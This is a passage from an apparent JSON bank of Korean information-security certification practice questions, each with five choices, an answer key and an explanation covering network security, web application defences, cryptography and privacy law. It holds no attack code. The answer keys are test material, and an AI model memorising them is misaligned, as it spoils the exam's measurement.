        "CCMP (Counter Mode CBC-MAC Protocol)",
        "SAE (Simultaneous Authentication of Equals)",
        "TKIP (Temporal Key Integrity Protocol)",
        "WEP (Wired Equivalent Privacy)",
        "EAP-TLS"
      ],
      "answer": 2,
      "explanation": "WPA3 개인용(Personal) 표준은 Dragonfly 핸드셰이크 기반의 SAE(동시 동등 인증) 프로토콜을 사용하여 오프라인 딕셔너리 공격을 방어하고 전방향 보안(Forward Secrecy)을 제공합니다."
    },
    {
      "id": "written_r3_q18",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "다음 중 침입탐지시스템(IDS)에서 정상적인 사용자 활동을 침입이나 공격으로 잘못 판단하여 경보를 발생시키는 오류를 뜻하는 용어는?",
      "choices": [
        "True Positive (정탐 / 참 양성)",
        "True Negative (정상 식별 / 참 음성)",
        "False Positive (오탐 / 거짓 양성)",
        "False Negative (미탐 / 거짓 음성)",
        "Zero-Day Exploit"
      ],
      "answer": 3,
      "explanation": "False Positive(오탐)은 비공격/정상 행위를 공격으로 잘못 판단한 오류이고, False Negative(미탐)은 실제 공격을 탐지하지 못하고 정상으로 통과시킨 오류입니다."
    },
    {
      "id": "written_r3_q19",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "Snort 룰 헤더에서 외부 인터넷의 임의 포트에서 내부 웹서버(192.168.1.100)의 80번 포트로 향하는 모든 TCP 트래픽을 감시하기 위한 룰 헤더 구문으로 가장 올바른 것은?",
      "choices": [
        "drop ip any any <> 192.168.1.100 80",
        "alert tcp any any -> 192.168.1.100 80",
        "alert tcp 192.168.1.100 80 -> any any",
        "pass udp any any -> 192.168.1.100 80",
        "log tcp 192.168.1.100 any -> any 80"
      ],
      "answer": 2,
      "explanation": "Snort 룰 헤더의 기본 형식은 [Action] [Protocol] [SrcIP] [SrcPort] [Direction] [DstIP] [DstPort]입니다. 따라서 'alert tcp any any -> 192.168.1.100 80'이 정확합니다."
    },
    {
      "id": "written_r3_q20",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "네트워크 접근제어(NAC, Network Access Control) 솔루션의 주요 기능에 해당하지 않는 것은?",
      "choices": [
        "사용자 역할(RBAC)에 따른 네트워크 VLAN 동적 할당",
        "패킷의 페이로드를 실시간 난독화 및 디코딩하여 SQL 인젝션을 원천 차단",
        "IP/MAC 주소 바인딩을 통한 비인가 단말 접속 통제",
        "미인증 단말기의 네트워크 격리 및 등록 안내(Captive Portal)",
        "단말기의 무결성 점검 (백신 설치 유무, 최신 보안패치 적용 상태 확인)"
      ],
      "answer": 2,
      "explanation": "페이로드를 분석하여 SQL 인젝션 등 웹 공격을 차단하는 것은 웹방화벽(WAF)의 기능입니다. NAC는 단말의 보안 상태 점검, 사용자 인증, 네트워크 접속 통제 및 격리를 담당합니다."
    },
    {
      "id": "written_r3_q21",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "SQL 인젝션 공격을 예방하기 위한 소프트웨어 개발보안 조치 중 동적 쿼리 조립을 금지하고 컴파일된 쿼리에 파라미터를 안전하게 바인딩하는 기법은?",
      "choices": [
        "Statement 사용 및 문자열 결합(+)",
        "X-Frame-Options 헤더 설정",
        "PreparedStatement",
        "HTML Entity 치환 라이브러리 적용",
        "클라이언트 자바스크립트 유효성 검증"
      ],
      "answer": 3,
      "explanation": "PreparedStatement를 사용하면 쿼리의 문법적 구조가 먼저 컴파일된 후 입력값이 단순한 데이터(리터럴)로 바인딩되므로, 악의적인 SQL 구문이 쿼리 구조를 변조하지 못합니다."
    },
    {
      "id": "written_r3_q22",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "XSS(Cross-Site Scripting) 공격의 3대 유형에 해당하지 않는 것은?",
      "choices": [
        "Universal XSS (UXSS)",
        "Blind SQL Injection",
        "DOM-based XSS",
        "Stored (Persistent) XSS",
        "Reflected (Non-persistent) XSS"
      ],
      "answer": 2,
      "explanation": "Blind SQL Injection은 SQL 인젝션 공격 유형입니다. XSS 공격은 저장형(Stored), 반사형(Reflected), DOM 기반(DOM-based)으로 분류됩니다."
    },
    {
      "id": "written_r3_q23",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "웹 브라우저에서 document.cookie와 같은 자바스크립트 API를 통해 세션 쿠키를 탈취하지 못하도록 보호하는 HTTP 쿠키 플래그는?",
      "choices": [
        "HttpOnly",
        "Path=/",
        "Domain",
        "Secure",
        "SameSite=Strict"
      ],
      "answer": 1,
      "explanation": "HttpOnly 플래그가 설정된 쿠키는 브라우저의 클라이언트 스크립트(JavaScript)에서 접근할 수 없게 차단되어, XSS 취약점이 발생하더라도 쿠키 탈취를 방지합니다."
    },
    {
      "id": "written_r3_q24",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "CSRF(Cross-Site Request Forgery) 공격을 방어하기 위한 대책으로 가장 적절한 것은?",
      "choices": [
        "서버 응답에서 Server 헤더 정보를 숨긴다.",
        "SSL/TLS 암호화 통신(HTTPS)만 단독으로 적용한다.",
        "사용자 입력 데이터에서 SQL 예약어를 필터링한다.",
        "클라이언트 화면에서 비밀번호를 마스킹 처리한다.",
        "요청마다 예측 불가능한 CSRF 토큰을 검증하고 SameSite 쿠키를 적용한다"
      ],
      "answer": 5,
      "explanation": "CSRF는 인증된 피해자의 브라우저 권한을 이용해 비인가 요청을 발생시키는 공격이므로, 예측 불가능한 동적 CSRF 토큰 검증, 재인증 요구, SameSite=Strict/Lax 쿠키 적용이 핵심 대책입니다."
    },
    {
      "id": "written_r3_q25",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "파일 업로드 취약점을 방지하기 위한 소프트웨어 개발보안 3대 수칙으로 가장 올바른 조합은?",
      "choices": [
        "화이트리스트 확장자 검증, 업로드 파일명 난수화(UUID), 업로드 디렉토리의 실행 권한 박탈",
        "확장자 대소문자 변환 허용, 업로드 디렉토리 웹 루트(WebRoot) 내 위치, DB 저장 배제",
        "블랙리스트 확장자 검증, 원본 파일명 유지, 업로드 디렉토리 실행 권한 부여",
        "파일 크기 제한만 10MB로 설정하고 확장자는 무제한 허용",
        "클라이언트 자바스크립트 검증만 적용, 실행 파일 허용, 홈 디렉토리에 저장"
      ],
      "answer": 1,
      "explanation": "파일 업로드 보안은 1) 허용된 확장자만 명시하는 화이트리스트 검증, 2) 파일명 난수화(UUID) 및 웹 루트 외부 저장, 3) 웹서버 설정에서 해당 디렉토리의 스크립트 실행 권한 제거가 3대 원칙입니다."
    },
    {
      "id": "written_r3_q26",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "아파치(Apache) 웹서버에서 웹 브라우저로 특정 디렉토리에 접근했을 때 index.html 파일이 없더라도 디렉토리 내부의 파일 목록이 화면에 노출되지 않도록 설정하는 지시자는?",
      "choices": [
        "ServerTokens Prod",
        "DirectoryIndex disabled",
        "Options +FollowSymLinks",
        "AllowOverride None",
        "Options -Indexes"
      ],
      "answer": 5,
      "explanation": "httpd.conf의 Directory 블록에서 'Options -Indexes'를 지정하면 디렉토리 리스팅(Directory Indexing)이 비활성화되어 파일 목록 노출 취약점이 제거됩니다."
    },
    {
      "id": "written_r3_q27",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "이메일 송신자가 도메인 소유자의 승인을 받은 공인된 메일 서버인지 검증하기 위해 DNS TXT 레코드에 공인 IP 주소 목록을 게시하는 이메일 인증 기술은?",
      "choices": [
        "PGP",
        "DKIM (DomainKeys Identified Mail)",
        "SPF (Sender Policy Framework)",
        "DMARC (Domain-based Message Authentication)",
        "S/MIME"
      ],
      "answer": 3,
      "explanation": "SPF는 DNS의 TXT 레코드에 해당 도메인을 대신해 메일을 발송할 수 있는 공인 IP 주소를 등록하여 메일 발송 서버의 진위 여부를 판별하는 기술입니다."
    },
    {
      "id": "written_r3_q28",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "데이터베이스 암호화 방식 중 DBMS 엔진 내부에서 자체적으로 테이블스페이스나 파일 단위로 데이터를 자동 암·복호화하여 애플리케이션의 쿼리 수정이 전혀 필요 없는 방식은?",
      "choices": [
        "API 방식",
        "Plug-In 방식",
        "하이브리드 방식",
        "KMS 방식",
        "TDE"
      ],
      "answer": 5,
      "explanation": "TDE(투명한 데이터 암호화)는 DBMS 커널 수준에서 저장소(Datafile, Tablespace)를 암호화하므로 기존 응용프로그램의 소스코드나 SQL 쿼리를 수정할 필요가 없습니다."
    },
    {
      "id": "written_r3_q29",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "SSRF(Server-Side Request Forgery) 공격에 대한 설명으로 가장 올바른 것은?",
      "choices": [
        "사용자의 브라우저를 속여 의도하지 않은 금융 이체를 발생시키는 공격이다.",
        "DB 쿼리의 참·거짓 응답 시간을 지연시키는 공격이다.",
        "클라이언트 화면에 투명한 iframe을 띄워 클릭을 유도하는 공격이다.",
        "서버가 공격자가 의도한 내부망 주소나 외부 URL로 요청을 보내 내부 자원을 탈취하는 공격이다",
        "서버의 메모리 힙 공간을 조작하여 임의 코드를 실행하는 공격이다."
      ],
      "answer": 4,
      "explanation": "SSRF는 서버 측에서 외부 자원을 페치(fetch)하는 로직을 악용하여, 방화벽 뒤에 숨겨진 내부 인프라(127.0.0.1, 169.254.169.254 메타데이터 서버 등)에 비인가 요청을 발생시키는 취약점입니다."
    },
    {
      "id": "written_r3_q30",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "전자상거래 보안 프로토콜인 SET(Secure Electronic Transaction)에서 고객의 주문 정보는 상점만 볼 수 있고 고객의 결제 정보(신용카드 번호)는 금융기관만 볼 수 있도록 이중으로 서명하는 기술은?",
      "choices": [
        "이중 서명 (Dual Signature)",
        "위임 서명 (Proxy Signature)",
        "전자 봉투 (Digital Envelope)",
        "은닉 서명 (Blind Signature)",
        "다중 서명 (Multi Signature)"
      ],
      "answer": 1,
      "explanation": "SET의 이중 서명(Dual Signature)은 주문 정보의 해시값과 결제 정보의 해시값을 결합하여 고객의 개인키로 서명함으로써, 상점에는 결제 정보를 숨기고 금융기관에는 주문 세부 내역을 숨기는 기술입니다."
    },
    {
      "id": "written_r3_q31",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "블록 암호 알고리즘 구조 중 입력을 좌우 반으로 나누어 한쪽에만 라운드 함수를 적용하고 좌우를 교환(Swap)하며, 암호화와 복호화 과정이 동일한 구조는?",
      "choices": [
        "스트림 암호 구조 (RC4)",
        "Feistel 구조 (DES 등)",
        "해시 트리 구조 (Merkle Tree)",
        "공개키 암호 구조 (RSA)",
        "SPN 구조 (AES, ARIA 등)"
      ],
      "answer": 2,
      "explanation": "Feistel 구조는 데이터를 좌우 블록(L, R)으로 양분하여 라운드를 수행하며, 역원이 존재하지 않아도 복호화가 가능합니다(DES, SEED 등). 반면 SPN은 Substitution-Permutation Network 구조로 전체 블록을 병렬 처리합니다(AES, ARIA)."
    },
    {
      "id": "written_r3_q32",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "미국 표준 블록 암호화 알고리즘인 AES(Advanced Encryption Standard)의 블록 크기와 지원하는 키 길이로 올바른 것은?",
      "choices": [
        "블록 크기: 64비트, 키 길이: 128비트",
        "블록 크기: 128비트, 키 길이: 128 / 192 / 256비트",
        "블록 크기: 128비트, 키 길이: 64 / 128비트",
        "블록 크기: 64비트, 키 길이: 56비트",
        "블록 크기: 256비트, 키 길이: 256비트 단독"
      ],
      "answer": 2,
      "explanation": "AES(Rijndael)는 블록 크기가 128비트로 고정되어 있으며, 키 길이에 따라 128비트(10라운드), 192비트(12라운드), 256비트(14라운드)를 지원합니다."
    },
    {
      "id": "written_r3_q33",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "블록 암호 운용 모드 중 이전 라운드의 암호문 블록을 현재 평문 블록과 XOR 연산한 후 암호화하며, 초기화 벡터(IV)를 필요로 하는 모드는?",
      "choices": [
        "CTR (Counter) 모드",
        "CBC (Cipher Block Chaining) 모드",
        "OFB (Output Feedback) 모드",
        "CFB (Cipher Feedback) 모드",
        "ECB (Electronic Codebook) 모드"
      ],
      "answer": 2,
      "explanation": "CBC 모드는 직전 단계의 암호문 블록과 현재 평문 블록을 XOR한 후 암호화 알고리즘을 거칩니다. 첫 블록에는 초기화 벡터(IV)가 사용됩니다."
    },
    {
      "id": "written_r3_q34",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "암호학적 해시 함수의 성질 중 주어진 해시값 h에 대해 H(x) = h를 만족하는 입력값 x를 찾는 것이 계산적으로 불가능해야 함을 의미하는 성질은?",
      "choices": [
        "제1 역상 저항성 (단방향성)",
        "완전성",
        "충돌 저항성 (강한 충돌 저항성)",
        "눈사태 효과 (Avalanche Effect)",
        "제2 역상 저항성 (약한 충돌 저항성)"
      ],
      "answer": 1,
      "explanation": "제1 역상 저항성(Pre-image Resistance)은 출력값(해시값)이 주어졌을 때 원래의 입력값을 역산하기 불가능해야 한다는 성질(단방향성)입니다."
    },
    {
      "id": "written_r3_q35",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "공개키 인증서 폐기 상태를 실시간으로 확인하기 위해, CRL(인증서 폐기 목록) 다운로드 방식의 시간 지연 및 대역폭 낭비를 개선하여 클라이언트가 인증서 상태를 즉시 질의하는 온라인 프로토콜은?",
      "choices": [
        "X.509 v3",
        "SCEP (Simple Certificate Enrollment Protocol)",
        "CMP (Certificate Management Protocol)",
        "OCSP (온라인 인증서 상태 확인)",
        "PKCS #11"
      ],
      "answer": 4,
      "explanation": "OCSP(RFC 6960)는 인증서의 일련번호를 기반으로 폐기 여부를 실시간(Good, Revoked, Unknown) 질의 및 응답받을 수 있도록 설계된 경량 프로토콜입니다."
    },
    {
      "id": "written_r3_q36",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "보안 모델 중 군사적 보안 요구를 반영하여 기밀성(Confidentiality) 보장을 목적으로 설계되었으며, 단순 보안 규칙(No Read Up)과 *-보안 규칙(No Write Down)을 적용하는 모델은?",
      "choices": [
        "벨-라파둘라 모델 (BLP Model)",
        "만리장성 모델 (Chinese Wall Model)",
        "클락-윌슨 모델 (Clark-Wilson Model)",
        "비바 무결성 모델 (Biba Model)",
        "만다토리 모델 (MAC Model)"
      ],
      "answer": 1,
      "explanation": "BLP(Bell-LaPadula) 모델은 기밀성을 최우선으로 하며, 상위 등급 문서를 읽을 수 없고(No Read Up) 하위 등급으로 문서를 작성할 수 없는(No Write Down) 규칙을 가집니다."
    },
    {
      "id": "written_r3_q37",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "금융 거래 등에서 이해상충(Conflict of Interest)을 방지하기 위해 사용자가 이전에 접근한 데이터 집합에 따라 다른 경쟁 업체의 데이터에 접근하지 못하도록 동적으로 장벽을 형성하는 보안 모델은?",
      "choices": [
        "접근제어 행렬 (Access Control Matrix)",
        "벨-라파둘라 모델 (BLP)",
        "만리장성(Chinese Wall) 모델",
        "격자 모델 (Lattice Model)",
        "비바 모델 (Biba)"
      ],
      "answer": 3,
      "explanation": "차이니즈 월(Chinese Wall, Brewer-Nash) 모델은 주체의 이전 접근 이력을 추적하여 이해상충 관계에 있는 데이터 세그먼트 간의 정보 흐름을 동적으로 차단하는 모델입니다."
    },
    {
      "id": "written_r3_q38",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "정량적 위험 분석에서 단일 손실 예상액(SLE)을 구하는 올바른 공식은?",
      "choices": [
        "SLE = 자산 가치(AV) - 위험 감소치",
        "SLE = 연간 손실 예상액(ALE) / 노출 계수(EF)",
        "SLE = 자산 가치(AV) × 노출 계수(EF)",
        "SLE = 위험도 × 취약점 가중치",
        "SLE = 연간 발생 빈도(ARO) × 자산 가치(AV)"
      ],
      "answer": 3,
      "explanation": "단일 손실 예상액 SLE(Single Loss Expectancy) = 자산 가치 AV(Asset Value) × 노출 계수 EF(Exposure Factor)입니다. 또한 연간 손실 예상액 ALE = SLE × ARO(연간 발생 빈도)입니다."
    },
    {
      "id": "written_r3_q39",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "재해복구시스템(DRS)의 복구 수준별 센터 유형 중 주 센터와 완전히 동일한 수준의 하드웨어와 실시간 데이터 미러링을 구축하여 재해 발생 시 수 분 내에 서비스 복구가 가능한 방식은?",
      "choices": [
        "Cold Site (콜드 사이트)",
        "Mirror Site (미러 사이트)",
        "Hot Site (핫 사이트)",
        "Mobile Site",
        "Warm Site (웜 사이트)"
      ],
      "answer": 2,
      "explanation": "미러 사이트는 주 센터와 동일한 시스템을 구축하고 데이터를 실시간 복제(동기식)하여 RTO=0(즉각/수분 이내), RPO=0을 달성하는 최고 비용의 DRS 유형입니다."
    },
    {
      "id": "written_r3_q40",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "전자서명에서 송신자가 메시지를 자신의 개인키로 암호화하고, 수신자가 송신자의 공개키로 복호화함으로써 달성할 수 있는 보안 기능의 조합으로 가장 올바른 것은?",
      "choices": [
        "기밀성, 인증, 접근통제",
        "기밀성, 가용성, 부인방지",
        "가용성, 무결성, 확장성",
        "기밀성, 익명성, 책임추적성",
        "인증, 무결성, 부인방지"
      ],
      "answer": 5,
      "explanation": "전자서명(송신자 개인키 서명)은 메시지가 송신자에 의해 작성되었음을 입증(인증), 전송 중 변조되지 않았음(무결성), 나중에 발송 사실을 부인할 수 없음(부인방지)을 제공합니다. (기밀성은 수신자의 공개키로 암호화해야 달성됨)"
    },
    {
      "id": "written_r3_q41",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "개인정보 보호법상 원칙적으로 처리가 금지되며 법령의 구체적 위임이나 별도의 명시적 동의가 있어야만 처리할 수 있는 고유식별정보 4가지에 해당하지 않는 것은?",
      "choices": [
        "운전면허번호",
        "외국인등록번호",
        "주민등록번호",
        "여권번호",
        "신용카드번호"
      ],
      "answer": 5,
      "explanation": "개인정보 보호법 시행령 제19조에 따른 고유식별정보 4가지는 주민등록번호, 여권번호, 운전면허번호, 외국인등록번호입니다. 신용카드번호는 고유식별정보에 해당하지 않습니다."
    },
    {
      "id": "written_r3_q42",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "개인정보의 안전성 확보조치 기준에 따라 개인정보취급자가 개인정보처리시스템에 접속하여 개인정보를 처리한 접속기록의 최소 보관 기간에 대한 설명으로 올바른 것은?",
      "choices": [
        "접속기록은 5년간 보관해야 한다고 본다.",
        "5만 명 미만 시스템은 접속기록을 보관할 의무가 면제된다.",
        "모든 시스템은 예외 없이 3년 이상 보관해야 한다.",
        "최소 1년, 5만명 이상·고유식별정보·민감정보 처리 시 2년 이상 보관",
        "접속기록은 최소 6개월만 보관하면 충분하다."
      ],
      "answer": 4,
      "explanation": "안전성 확보조치 기준 제8조에 따라 접속기록은 기본 1년 이상 보관·관리해야 하며, 5만 명 이상 정보주체 개인정보 또는 고유식별정보/민감정보 처리 시스템은 최소 2년 이상 보관해야 합니다."
    },
    {
      "id": "written_r3_q43",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "개인정보처리자가 개인정보 유출 사실을 알게 되었을 때 지체 없이 정보주체에게 통지하고 개인정보보호위원회 또는 한국인터넷진흥원(KISA)에 신고해야 하는 법정 기한으로 올바른 것은?",
      "choices": [
        "48시간 이내",
        "24시간 이내",
        "72시간 이내",
        "14일 이내",
        "5일 이내"
      ],
      "answer": 3,
      "explanation": "개정 개인정보 보호법 제34조에 따라 개인정보가 유출된 사실을 안 때에는 지체 없이(정당한 사유가 없는 한 72시간 이내) 정보주체에게 통지하고, 1천 명 이상 유출된 경우 전문기관(보호위/KISA)에 신고해야 합니다."
    },
    {
      "id": "written_r3_q44",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "ISMS-P 인증 기준(총 102개)의 3대 영역과 각 영역별 세부 기준 개수로 올바르게 짝지어진 것은?",
      "choices": [
        "1영역 기본요건(10개) / 2영역 침해대응(70개) / 3영역 개인정보(22개)",
        "1영역 관리체계 수립 및 운영(16개) / 2영역 보호대책 요구사항(64개) / 3영역 개인정보 처리단계별 요구사항(22개)",
        "1영역 인적보안(15개) / 2영역 시스템보안(65개) / 3영역 법적준거성(22개)",
        "1영역 관리체계(20개) / 2영역 기술보안(50개) / 3영역 물리보안(32개)",
        "1영역 기밀성(30개) / 2영역 무결성(40개) / 3영역 가용성(32개)"
      ],
      "answer": 2,
      "explanation": "ISMS-P 인증 기준은 1영역 관리체계 수립 및 운영 16개, 2영역 보호대책 요구사항 64개, 3영역 개인정보 처리단계별 요구사항 22개로 총 102개 기준입니다."
    },
    {
      "id": "written_r3_q45",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "정보통신망법상 정보보호최고책임자(CISO)의 겸직 제한 규정이 적용되는 대기업의 기준으로 올바른 것은?",
      "choices": [
        "자산총액 5조 원 이상 또는 5천억 원 이상 ISMS 의무대상 기업",
        "ISMS 인증을 자율 신청한 모든 중소기업과 소상공인",
        "자본금 100억 원 이상인 코스닥 상장사 전체",
        "연간 매출액 1천억 원 이상인 모든 법인과 단체",
        "직원 수 1,000명 이상인 모든 기업과 공공기관"
      ],
      "answer": 1,
      "explanation": "정보통신망법 제45조의3에 따라 자산총액 5조 원 이상인 정보통신서비스 제공자 또는 자산총액 5천억 원 이상이면서 ISMS 의무대상자인 기업의 CISO는 정보기술(CIO)이나 기타 임원 직무를 겸직할 수 없습니다."
    },
    {
      "id": "written_r3_q46",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "개인정보 보호법상 개인정보의 파기 의무에 따라 보유기간의 경과, 개인정보의 처리 목적 달성 등 개인정보가 불필요하게 되었을 때 파기해야 하는 기한으로 올바른 것은?",
      "choices": [
        "불필요하게 된 날로부터 14일 이내",
        "해당 분기의 종료일까지 보관",
        "불필요하게 된 날부터 30일 이내",
        "불필요하게 된 날로부터 10일 이내",
        "불필요하게 된 날부터 5일 이내"
      ],
      "answer": 5,
      "explanation": "개인정보 보호법 제21조 및 시행령 제16조에 따라 개인정보가 불필요하게 되었을 때에는 정당한 사유가 없는 한 그로부터 5일 이내에 영구 파기해야 합니다."
    },
    {
      "id": "written_r3_q47",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "정보통신기반 보호법에 따른 주요정보통신기반시설 취약점 분석·평가의 법정 주기로 올바른 것은?",
      "choices": [
        "반기 1회 실시",
        "3년에 1회 실시",
        "침해사고 발생 시에만 실시",
        "2년에 1회 실시",
        "매년 1회 이상 정기적 실시"
      ],
      "answer": 5,
      "explanation": "정보통신기반 보호법 제9조에 따라 관리기관의 장은 소관 주요정보통신기반시설에 대하여 매년 취약점을 분석·평가하여야 합니다."
    },
    {
      "id": "written_r3_q48",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "전자서명법상 공인전자서명 제도가 폐지된 이후 전자서명의 효력에 관한 원칙으로 가장 올바른 것은?",
      "choices": [
        "전자서명은 법정에서 서면 증거로서의 효력을 상실하였다.",
        "금융기관용 공동인증서만 유일한 공적 효력을 인정받는다.",
        "전자서명이라는 이유만으로 효력이 부인되지 않고, 약정에 따른 서명도 효력이 있다",
        "블록체인 기반 전자서명만 법적 효력이 인정된다고 본다.",
        "정부가 인증한 단 1개의 전자서명만 법적 효력을 가진다."
      ],
      "answer": 3,
      "explanation": "2020년 개정 전자서명법에 따라 공인인증서 제도가 폐지되고 다양한 민간 전자서명(카카오, 네이버, 패스 등)이 동일한 법적 효력을 갖게 되었습니다."
    },
    {
      "id": "written_r3_q49",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "개인정보 보호법상 개인정보 침해 사고로 인하여 정보주체가 입은 손해에 대해 법원이 인정할 수 있는 징벌적 손해배상액의 상한으로 올바른 것은?",
      "choices": [
        "손해액의 2배 범위",
        "정액 10억 원 한도",
        "손해액의 3배를 넘지 않는 범위",
        "손해액의 5배를 넘지 않는 범위",
        "손해액의 10배를 넘지 않는 범위"
      ],
      "answer": 4,
      "explanation": "개인정보 보호법 제39조 제3항에 따라 개인정보처리자의 고의 또는 중대한 과실로 인하여 개인정보가 분실·도난·유출·위조·변조 또는 훼손된 경우 손해액의 5배를 넘지 않는 범위에서 배상액을 정할 수 있습니다."
    },
    {
      "id": "written_r3_q50",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "클라우드 컴퓨팅 보안 가이드라인에 따라 클라우드 서비스 이용자(고객)와 공급자(CSP) 간의 보안 책임 분무 모델(Shared Responsibility Model)에 관한 설명으로 가장 올바른 것은?",
      "choices": [
        "IaaS에서 물리 인프라와 하이퍼바이저는 사업자가, 게스트 OS 패치와 애플리케이션 보안은 이용자가 담당한다",
        "물리적 보안은 이용자가 담당하고 애플리케이션 보안은 클라우드 사업자가 전담한다.",
        "모든 보안 책임은 클라우드 사업자에게 있으며 이용자는 책임이 없다.",
        "IaaS와 SaaS 모두 보안 책임 분담 비율이 동일하게 적용된다.",
        "이용자는 데이터 암호화 책임만 지고 나머지는 모두 사업자가 부담한다."
      ],
      "answer": 1,
      "explanation": "IaaS(Infrastructure as a Service) 모델에서는 CSP가 물리 인프라, 전력, 네트워크, 가상화 하이퍼바이저를 책임지며, 고객은 가상머신 내의 게스트 OS, 방화벽 설정, 미들웨어, 애플리케이션, 데이터의 보안을 책임집니다."
    },
    {
      "id": "written_r4_q1",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "리눅스 커널의 권한 통제 모델 중 전통적인 임의적 접근통제(DAC)의 한계를 극복하고, 프로세스와 객체마다 보안 컨텍스트(라벨)를 부여하여 강제적 접근통제(MAC)를 구현하는 커널 보안 모듈은?",
      "choices": [
        "iptables",
        "Chroot",
        "SELinux",
        "AppArmor",
        "PAM"
      ],
      "answer": 3,
      "explanation": "SELinux는 미국 NSA가 개발한 리눅스 커널용 MAC(강제적 접근통제) 보안 서브시스템으로, 주체(프로세스)와 객체(파일, 소켓 등)에 Type Enforcement 라벨을 부여해 root 권한 탈취 시에도 피해를 격리합니다."
    },
    {
      "id": "written_r4_q2",
      "exam": 4,
      "exam_name": "4회 필기 고난도 심화 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "리눅스 시스템에서 특정 디렉토리에 생성된 파일은 오직 파일의 소유자나 root 관리자만이 삭제 또는 이름 변경을 할 수 있도록 제한하는 특수 권한은?",
      "choices": [
        "Append Only (+a)",
        "Immutable (+i)",
        "Sticky Bit (1000)",
        "SetUID (4000)",
        "SetGID (2000)"
      ],
      "answer": 3,
